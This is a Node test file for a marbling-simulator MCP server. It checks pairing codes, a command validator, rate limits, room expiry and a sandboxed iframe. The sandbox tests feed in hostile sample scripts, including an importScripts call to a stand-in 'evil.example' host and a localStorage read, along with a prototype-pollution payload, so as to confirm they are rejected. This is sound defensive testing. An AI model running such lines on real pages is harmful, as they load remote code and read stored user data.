// Run with: node --test mcp.test.mjs
import test from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { existsSync, readdirSync } from 'node:fs';
import { join } from 'node:path';
import {
  IDLE_TIMEOUT_MS,
  MAX_CALLS_PER_MINUTE,
  MAX_CALLS_PER_SESSION,
  checkRoomAccess,
  createRoomMeta,
  generateCode,
  normalizeCode,
  verifyCode,
} from './mcp/core.js';
import { buildSandboxWorkerSource, validateCommands } from './mcp/sandbox-core.js';
import worker, { SessionRoom } from './worker/index.js';

const TEST_SECRET = 'test'.repeat(8);

test('self-checking Crockford Base32 codes normalize and reject every tamper flip', async () => {
  const issued = await generateCode(TEST_SECRET);
  assert.match(issued.code, /^[0-9A-HJKMNP-TV-Z]{4}-[0-9A-HJKMNP-TV-Z]{4}-[0-9A-HJKMNP-TV-Z]{4}$/);
  assert.equal(normalizeCode(issued.code.toLowerCase().replaceAll('-', ' ')), issued.normalized);

  const ok = await verifyCode(issued.code.replaceAll('-', ''), TEST_SECRET);
  assert.equal(ok.valid, true);
  assert.equal(ok.roomKey, issued.roomKey);
  assert.equal(ok.codeHash, issued.codeHash);

  const ALPHABET = '0123456789ABCDEFGHJKMNPQRSTVWXYZ';
  for (let i = 0; i < issued.normalized.length; i++) {
    const orig = issued.normalized[i];
    const flipped = ALPHABET[(ALPHABET.indexOf(orig) + 7) % ALPHABET.length];
    const tampered = issued.normalized.slice(0, i) + flipped + issued.normalized.slice(i + 1);
    const bad = await verifyCode(tampered, TEST_SECRET);
    assert.equal(bad.valid, false, `flipped char ${i} must fail MAC verification`);
  }
  assert.equal((await verifyCode('too-short', TEST_SECRET)).valid, false);
});

test('sandbox command validator enforces allowlist, prototype hygiene, and work caps', () => {
  const valid = validateCommands([
    ['recordStart', { width: 1920, speed: 1, holdEnd: 2 }],
    ['simulator', { id: 'marangoni' }],
    ['seed', { value: 42 }],
    ['fillDots', { count: 120, rings: 2 }],
    ['settle', null],
    ['__together_begin', null],
    ['vortex', { x: 40, y: 50, circulation: -30, duration: 4 }],
    ['vortex', { x: 60, y: 50, circulation: 30, duration: 4 }],
    ['__together_end', null],
    ['recordStop', {}],
  ]);
  assert.equal(valid.ok, true);
  assert.equal(valid.commands.length, 10);

  assert.equal(validateCommands([['recordStart', { width: 999999 }]]).ok, false);
  assert.equal(validateCommands([['recordStart', { speed: 100 }]]).ok, false);
  assert.equal(validateCommands([['eval', { code: '1+1' }]]).ok, false);
  assert.equal(validateCommands([['fillDots', { count: 1e9 }]]).ok, false);
  assert.equal(validateCommands([['spray', { n: 900 }]]).ok, false);
  assert.equal(validateCommands([['fullRake', { teeth: 500 }]]).ok, false);
  assert.equal(validateCommands([['drop', { x: 50, y: NaN }]]).ok, false);
  assert.equal(validateCommands([['__together_begin', null]]).ok, false);

  const protoObj = JSON.parse('{"x":50,"__proto__":{"polluted":true}}');
  assert.equal(validateCommands([['drop', protoObj]]).ok, false);

  const tooMany = Array.from({ length: 2001 }, () => ['drop', { x: 50, y: 50 }]);
  assert.equal(validateCommands(tooMany).ok, false);

  const src = buildSandboxWorkerSource();
  assert.ok(src.includes('BUILTIN_PALETTES') && src.includes('together'));
});

test('SessionRoom metadata and alarm lifecycle enforce 30m idle and budgets', async () => {
  const issued = await generateCode(TEST_SECRET);
  const t0 = 1_000_000;
  const meta = createRoomMeta({ codeHash: issued.codeHash, browserTicketHash: 't-hash', now: t0 });

  assert.equal(checkRoomAccess(meta, { codeHash: issued.codeHash, bytes: 100, now: t0 + 1000 }).ok, true);
  assert.equal(checkRoomAccess(meta, { codeHash: 'wrong', bytes: 100, now: t0 + 1000 }).ok, false);
  const exp = checkRoomAccess(meta, { codeHash: issued.codeHash, bytes: 100, now: t0 + IDLE_TIMEOUT_MS });
  assert.equal(exp.ok, false);
  assert.equal(exp.expired, true);

  const capped = { ...meta, calls: MAX_CALLS_PER_SESSION };
  assert.equal(checkRoomAccess(capped, { codeHash: issued.codeHash, bytes: 100, now: t0 + 1000 }).ok, false);

  const rate = { ...meta, minuteCalls: MAX_CALLS_PER_MINUTE };
  assert.equal(checkRoomAccess(rate, { codeHash: issued.codeHash, bytes: 100, now: t0 + 1000 }).ok, false);
  assert.equal(checkRoomAccess(rate, { codeHash: issued.codeHash, bytes: 100, now: t0 + 61_000 }).ok, true);

  // Mock Durable Object ctx + alarm() re-arm / shutdown
  const store = new Map();
  let nextAlarm = null;
  let cleared = false;
  const mockCtx = {
    storage: {
      get: async (k) => store.get(k),
      put: async (k, v) => { store.set(k, v); },
      setAlarm: async (ts) => { nextAlarm = ts; },
      deleteAll: async () => { cleared = true; store.clear(); },
    },
    getWebSockets: () => [],
    setWebSocketAutoResponse: () => {},
  };
  const room = new SessionRoom(mockCtx, { MCP_SIGNING_SECRET: TEST_SECRET });
  const now = Date.now();
  await mockCtx.storage.put('meta', createRoomMeta({ codeHash: issued.codeHash, browserTicketHash: 'abc', now }));
  await room.alarm();
  assert.ok(nextAlarm >= now + IDLE_TIMEOUT_MS - 1000 && !cleared, 'fresh room re-arms alarm');

  await mockCtx.storage.put('meta', createRoomMeta({ codeHash: issued.codeHash, browserTicketHash: 'abc', now: now - IDLE_TIMEOUT_MS - 1000 }));
  await room.alarm();
  assert.equal(cleared, true, 'expired room cleans up storage on alarm');
});

test('Worker fails closed on missing secrets/turnstile and rejects bad MCP codes before touching any DO', async () => {
  const reqMcp = (body, method = 'POST') => new Request('https://marbler.corporateshill.com/mcp', {
    method,
    headers: { 'Content-Type': 'application/json' },
    body: method === 'POST' ? (typeof body === 'string' ? body : JSON.stringify(body)) : undefined,
  });

  let doLookups = 0;
  const fakeEnv = {
    MCP_ENABLED: 'true',
    MCP_SIGNING_SECRET: TEST_SECRET,
    TURNSTILE_MODE: 'off',
    ROOMS: { idFromName: () => { doLookups++; return 'id'; }, get: () => ({ fetch: async () => new Response('{}') }) },
    ASSETS: { fetch: async () => new Response('asset') },
  };

  assert.equal((await worker.fetch(reqMcp({}), { ...fakeEnv, MCP_SIGNING_SECRET: '' })).status, 503);
  assert.equal((await worker.fetch(reqMcp({}), { ...fakeEnv, TURNSTILE_MODE: '' })).status, 503);
  assert.equal((await worker.fetch(reqMcp({}), { ...fakeEnv, TURNSTILE_MODE: 'on' })).status, 503);
  assert.equal((await worker.fetch(reqMcp({}), { ...fakeEnv, MCP_ENABLED: 'false' })).status, 503);
  assert.equal((await worker.fetch(reqMcp(null, 'GET'), fakeEnv)).status, 405);
  assert.equal((await worker.fetch(reqMcp('x'.repeat(70_000)), fakeEnv)).status, 413);

  const badRes = await worker.fetch(reqMcp({
    jsonrpc: '2.0',
    id: 1,
    method: 'tools/call',
    params: { name: 'marbler_state', arguments: { code: 'AAAA-BBBB-CCCC' } },
  }), fakeEnv);
  assert.equal(badRes.status, 200);
  const badBody = await badRes.json();
  assert.equal(badBody.result.isError, true);
  assert.equal(doLookups, 0, 'invalid pairing code MUST NOT wake any Durable Object');

  const sbWorkerRes = await worker.fetch(new Request('https://marbler.corporateshill.com/sandbox.html'), {
    ...fakeEnv,
    ASSETS: {
      fetch: async () => new Response('<html>sandbox</html>', {
        status: 200,
        headers: { 'Content-Type': 'text/html', 'Content-Security-Policy': "frame-ancestors 'none'" },
      }),
    },
  });
  assert.equal(sbWorkerRes.status, 200);
  const sbCsp = sbWorkerRes.headers.get('content-security-policy') || '';
  assert.match(sbCsp, /sandbox allow-scripts/);
  assert.match(sbCsp, /frame-ancestors 'self'/);
  assert.doesNotMatch(sbCsp, /frame-ancestors 'none'/);
});

test('Worker CREATE_RATE_LIMITER enforces per-IP limit on /api/session/create only', async () => {
  const rateCalls = [];
  let doLookups = 0;
  const fakeEnv = {
    MCP_ENABLED: 'true',
    MCP_SIGNING_SECRET: TEST_SECRET,
    TURNSTILE_MODE: 'off',
    CREATE_RATE_LIMITER: {
      limit: async ({ key }) => {
        rateCalls.push(key);
        return { success: key !== '198.51.100.10' };
      },
    },
    ROOMS: {
      idFromName: () => {
        doLookups++;
        return 'room-id';
      },
      get: () => ({
        fetch: async () => new Response(JSON.stringify({ expiresAt: Date.now() + IDLE_TIMEOUT_MS })),
      }),
    },
    ASSETS: { fetch: async () => new Response('asset') },
  };

  const reqCreate = (ip) => new Request('https://marbler.corporateshill.com/api/session/create', {
    method: 'POST',
    headers: {
      Origin: 'https://marbler.corporateshill.com',
      'CF-Connecting-IP': ip,
      'Content-Type': 'application/json',
    },
    body: '{}',
  });

  // IP A blocked by binding -> 429 with Retry-After: 60 and 0 DO wakeups
  const blocked = await worker.fetch(reqCreate('198.51.100.10'), fakeEnv);
  assert.equal(blocked.status, 429);
  assert.equal(blocked.headers.get('Retry-After'), '60');
  assert.equal(doLookups, 0);

  // IP B has its own independent key -> allowed through
  const allowed = await worker.fetch(reqCreate('203.0.113.25'), fakeEnv);
  assert.equal(allowed.status, 200);
  assert.equal(doLookups, 1);

  // /mcp must NEVER invoke CREATE_RATE_LIMITER
  const mcpRes = await worker.fetch(new Request('https://marbler.corporateshill.com/mcp', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': '198.51.100.10' },
    body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/list', params: {} }),
  }), fakeEnv);
  assert.equal(mcpRes.status, 200);

  assert.deepEqual(rateCalls, ['198.51.100.10', '203.0.113.25']);
});

test('server.mjs On Air flow + WebSocket + Playwright opaque-origin sandbox work end-to-end', async () => {
  const upstream = createServer((req, res) => { res.writeHead(200); res.end('{}'); });
  await new Promise((r) => upstream.listen(0, '127.0.0.1', r));
  process.env.OPENAI_BASE_URL = `http://127.0.0.1:${upstream.address().port}/v1`;
  process.env.OPENAI_API_KEY = 'test-key';

  const { server } = await import('./server.mjs');
  if (!server.listening) await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const port = server.address().port;
  const httpBase = `http://127.0.0.1:${port}`;
  const wsBase = `ws://127.0.0.1:${port}`;

  try {
    // 1. /sandbox.html carries strict opaque-origin CSP header
    const sbRes = await fetch(`${httpBase}/sandbox.html`);
    assert.equal(sbRes.status, 200);
    const csp = sbRes.headers.get('content-security-policy') || '';
    assert.match(csp, /sandbox allow-scripts/);
    assert.match(csp, /connect-src 'none'/);

    // 2. Real cross-browser Playwright test of <iframe sandbox="allow-scripts" src="/sandbox.html">
    // Tests Chromium, Firefox, and WebKit (Safari engine) if installed locally.
    const { chromium, firefox, webkit } = await import('./app/node_modules/playwright/index.mjs');
    const cache = join(process.env.HOME || '', 'Library/Caches/ms-playwright');
    const findCachedBin = (prefix, suffix) => {
      if (!existsSync(cache)) return null;
      for (const dir of readdirSync(cache).filter((d) => d.startsWith(prefix)).sort().reverse()) {
        const p = join(cache, dir, suffix);
        if (existsSync(p)) return p;
      }
      return null;
    };
    const candidates = [
      ['chromium', chromium, chromium.executablePath(), 'chrome-mac-arm64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing', 'chromium-'],
      ['webkit', webkit, webkit.executablePath(), 'pw_run.sh', 'webkit-'],
      ['firefox', firefox, firefox.executablePath(), 'firefox/Nightly.app/Contents/MacOS/firefox', 'firefox-'],
    ];
    let testedEngines = 0;
    for (const [label, btype, defaultBin, suffix, prefix] of candidates) {
      const bin = existsSync(defaultBin) ? defaultBin : findCachedBin(prefix, suffix);
      if (!bin) continue;
      let browser;
      let page;
      try {
        browser = await btype.launch({ executablePath: bin, headless: true });
        page = await browser.newPage();
      } catch {
        if (browser) await browser.close().catch(() => {});
        continue;
      }
      testedEngines++;
      try {
        await page.goto(`${httpBase}/how-it-works.html`);

        // Test a: valid marbling script (palette, seed, random, together, fillDots)
        const validResult = await page.evaluate(async ({ workerSource }) => {
          const iframe = document.createElement('iframe');
          iframe.setAttribute('sandbox', 'allow-scripts');
          iframe.src = '/sandbox.html';
          iframe.style.display = 'none';
          await new Promise((res, rej) => { iframe.onload = res; iframe.onerror = rej; document.body.appendChild(iframe); });
          window._testFrame = iframe;
          return new Promise((resolve) => {
            const onMsg = (ev) => {
              if (ev.source !== iframe.contentWindow) return;
              window.removeEventListener('message', onMsg);
              resolve({ origin: ev.origin, data: ev.data });
            };
            window.addEventListener('message', onMsg);
            iframe.contentWindow.postMessage({
              type: 'run',
              id: 1,
              source: `
                const s = seed(42);
                const r = random();
                const pal = palette('Solstice Spice');
                console.log('hi', 123);
                log('ok');
                bath({ color: pal.bath });
                fillDots({ count: 4, colors: pal.inks });
                settle();
                together(() => {
                  vortex({ x: 35, y: 50, circulation: -25, duration: 2 });
                  vortex({ x: 65, y: 50, circulation: 25, duration: 2 });
                });
                if (!(s === 42 && r > 0 && r < 1)) throw new Error('bad rng');
                return { s };
              `,
              workerSource,
              env: { aspect: 0.7, rngState: 1 },
              timeoutMs: 250,
              bootTimeoutMs: 3000,
            }, '*');
          });
        }, { workerSource: buildSandboxWorkerSource() });

        assert.equal(validResult.origin, 'null', `${label}: sandboxed iframe runs with opaque null origin`);
        assert.equal(validResult.data.ok, true, `${label}: ${validResult.data.error}`);
        const checked = validateCommands(validResult.data.commands);
        assert.equal(checked.ok, true, label);
        assert.equal(checked.commands[0][0], 'seed', label);
        assert.equal(checked.commands.at(-1)[0], '__together_end', label);
        assert.deepEqual(validResult.data.logs, ['hi 123', 'ok'], label);
        assert.equal(validResult.data.returnValue, '{"s":42}', label);

        // Test b: exfiltration / DOM / localStorage / importScripts / infinite loop all fail or terminate cleanly
        for (const hostile of [
          'localStorage.getItem("k");',
          'window.parent.document.body;',
          'importScripts("https://evil.example/x.js");',
          'recordStart({ width: 999999 });',
          'while (true) {}',
        ]) {
          const res = await page.evaluate(async ({ source, workerSource }) => {
            const iframe = window._testFrame;
            return new Promise((resolve) => {
              const onMsg = (ev) => {
                if (ev.source !== iframe.contentWindow) return;
                window.removeEventListener('message', onMsg);
                resolve(ev.data);
              };
              window.addEventListener('message', onMsg);
              iframe.contentWindow.postMessage({
                type: 'run', id: Math.random(), source, workerSource, env: { aspect: 0.7, rngState: 1 }, timeoutMs: 120, bootTimeoutMs: 3000,
              }, '*');
            });
          }, { source: hostile, workerSource: buildSandboxWorkerSource() });
          const checked = res.ok ? validateCommands(res.commands) : { ok: false };
          assert.ok(!res.ok || !checked.ok, `${label}: hostile script must fail cleanly: ${hostile}`);
        }
      } finally {
        await browser.close();
      }
    }
    assert.ok(testedEngines >= 1, 'at least one real browser engine verified sandbox.html');

    // 3. Full MCP HTTP + Node WebSocket session round-trip
    const cfg = await (await fetch(`${httpBase}/api/session/config`)).json();
    assert.equal(cfg.enabled, true);

    const created = await (await fetch(`${httpBase}/api/session/create`, { method: 'POST' })).json();
    assert.ok(created.code && created.roomKey && created.browserTicket);

    const mcp = (body) => fetch(`${httpBase}/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    }).then((r) => r.json());

    const init = await mcp({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26' } });
    assert.equal(init.result.serverInfo.name, 'marbler-on-air');

    const listed = await mcp({ jsonrpc: '2.0', id: 10, method: 'tools/list', params: {} });
    assert.deepEqual(
      listed.result.tools.map((t) => t.name),
      ['marbler_docs', 'marbler_state', 'marbler_run', 'marbler_clear', 'marbler_pull', 'marbler_save_palette', 'marbler_disconnect'],
    );

    const docs = await mcp({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'marbler_docs', arguments: { section: 'timeline' } } });
    assert.match(docs.result.content[0].text, /together/);

    const ws = new WebSocket(`${wsBase}/api/session/ws?room=${created.roomKey}`);
    let browserHidden = true;
    await new Promise((resolve, reject) => {
      ws.addEventListener('open', () => ws.send(JSON.stringify({ type: 'auth', ticket: created.browserTicket })));
      ws.addEventListener('message', (ev) => {
        const msg = JSON.parse(ev.data);
        if (msg.type === 'ready') resolve();
        if (msg.type === 'rpc') {
          if (msg.tool === 'marbler_state') {
            ws.send(JSON.stringify({
              type: 'rpc_result',
              id: msg.id,
              payload: {
                simulator: 'wake',
                seed: 42,
                view: 'simple',
                hidden: browserHidden,
                palettes: { current: 'Dark Academia', saved: ['Jazz Cup'], builtIn: ['Dark Academia'] },
                tank: { width: 1000, height: 700 },
                stats: { time: 1.5, shapes: 4, moving: false },
                script: 'seed(42);',
                ...(msg.args.includeImage ? { image: { base64: Buffer.from('fakejpg').toString('base64'), mimeType: 'image/jpeg' } } : {}),
              },
            }));
          } else if (msg.tool === 'marbler_run') {
            ws.send(JSON.stringify({
              type: 'rpc_result',
              id: msg.id,
              payload: {
                status: 'idle',
                mode: msg.args.mode,
                seed: 1849203112,
                logs: ['hi 123'],
                returnValue: 'ok',
                time: 0.5,
                shapes: 2,
                moving: false,
                hidden: false,
              },
            }));
          } else if (msg.tool === 'marbler_save_palette') {
            ws.send(JSON.stringify({
              type: 'rpc_result',
              id: msg.id,
              payload: { name: msg.args.palette.name, used: msg.args.use, hidden: false },
            }));
          } else if (msg.tool === 'marbler_clear') {
            ws.send(JSON.stringify({
              type: 'rpc_result',
              id: msg.id,
              payload: { cleared: true, simulator: 'wake', hidden: false },
            }));
          } else if (msg.tool === 'marbler_pull') {
            ws.send(JSON.stringify({
              type: 'rpc_result',
              id: msg.id,
              payload: {
                width: 768,
                height: 538,
                style: msg.args.style,
                clearedAfter: msg.args.clearAfter,
                simulator: 'wake',
                hidden: false,
                image: { base64: Buffer.from('fakepng').toString('base64'), mimeType: 'image/png' },
              },
            }));
          }
        }
      });
      ws.addEventListener('error', reject);
    });

    const stHidden = await mcp({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'marbler_state', arguments: { code: created.code } } });
    assert.match(stHidden.result.content[0].text, /hidden\/inactive/);

    browserHidden = false;
    const ran = await mcp({ jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'marbler_run', arguments: { code: created.code, script: 'seed(); drop({ x: 50, y: 50 });' } } });
    assert.equal(ran.result.isError, false);
    assert.match(ran.result.content[0].text, /Script applied.*seed: 1849203112/);
    assert.match(ran.result.content[0].text, /Output:\nhi 123/);
    assert.match(ran.result.content[0].text, /Returned: ok/);

    const badPal = await mcp({ jsonrpc: '2.0', id: 41, method: 'tools/call', params: { name: 'marbler_save_palette', arguments: { code: created.code, name: 'Dark Academia', bath: '#ffffff', inks: [{ color: '#112233' }] } } });
    assert.equal(badPal.result.isError, true);

    const savedPal = await mcp({ jsonrpc: '2.0', id: 42, method: 'tools/call', params: { name: 'marbler_save_palette', arguments: { code: created.code, name: 'Jazz Cup', bath: '#ffffff', inks: [{ color: '#00a8a8' }, { color: '#7b3fe4', shimmer: 0.2 }] } } });
    assert.equal(savedPal.result.isError, false);
    assert.match(savedPal.result.content[0].text, /Saved palette "Jazz Cup"/);

    const stImg = await mcp({ jsonrpc: '2.0', id: 5, method: 'tools/call', params: { name: 'marbler_state', arguments: { code: created.code, includeImage: true } } });
    assert.match(stImg.result.content[0].text, /"seed": 42/);
    assert.match(stImg.result.content[0].text, /Jazz Cup/);
    assert.equal(stImg.result.content[1].type, 'image');
    assert.equal(stImg.result.content[1].mimeType, 'image/jpeg');

    const pulled = await mcp({ jsonrpc: '2.0', id: 51, method: 'tools/call', params: { name: 'marbler_pull', arguments: { code: created.code, style: 'paper' } } });
    assert.equal(pulled.result.isError, false);
    assert.equal(pulled.result.content[1].type, 'image');
    assert.equal(pulled.result.content[1].mimeType, 'image/png');

    const clearedRes = await mcp({ jsonrpc: '2.0', id: 52, method: 'tools/call', params: { name: 'marbler_clear', arguments: { code: created.code } } });
    assert.equal(clearedRes.result.isError, false);
    assert.match(clearedRes.result.content[0].text, /Tank cleared/);

    // Drop WS -> grace-period asleep notice -> reconnect with ticket -> clean disconnect
    const closedWait = new Promise((r) => ws.addEventListener('close', r, { once: true }));
    ws.close(1000, 'backgrounded');
    await closedWait;
    const asleep = await mcp({ jsonrpc: '2.0', id: 6, method: 'tools/call', params: { name: 'marbler_state', arguments: { code: created.code } } });
    assert.equal(asleep.result.isError, true);
    assert.match(asleep.result.content[0].text, /asleep|backgrounded/);

    const ws2 = new WebSocket(`${wsBase}/api/session/ws?room=${created.roomKey}`);
    await new Promise((resolve) => {
      ws2.addEventListener('open', () => ws2.send(JSON.stringify({ type: 'auth', ticket: created.browserTicket })));
      ws2.addEventListener('message', (ev) => { if (JSON.parse(ev.data).type === 'ready') resolve(); });
    });

    const offPromise = new Promise((r) => ws2.addEventListener('message', (ev) => {
      const m = JSON.parse(ev.data);
      if (m.type === 'off_air') r(m.reason);
    }));
    const disc = await mcp({ jsonrpc: '2.0', id: 7, method: 'tools/call', params: { name: 'marbler_disconnect', arguments: { code: created.code } } });
    assert.equal(disc.result.isError, false);
    assert.equal(await offPromise, 'ai_disconnect');
    ws2.close();
  } finally {
    server.close();
    upstream.close();
  }
});
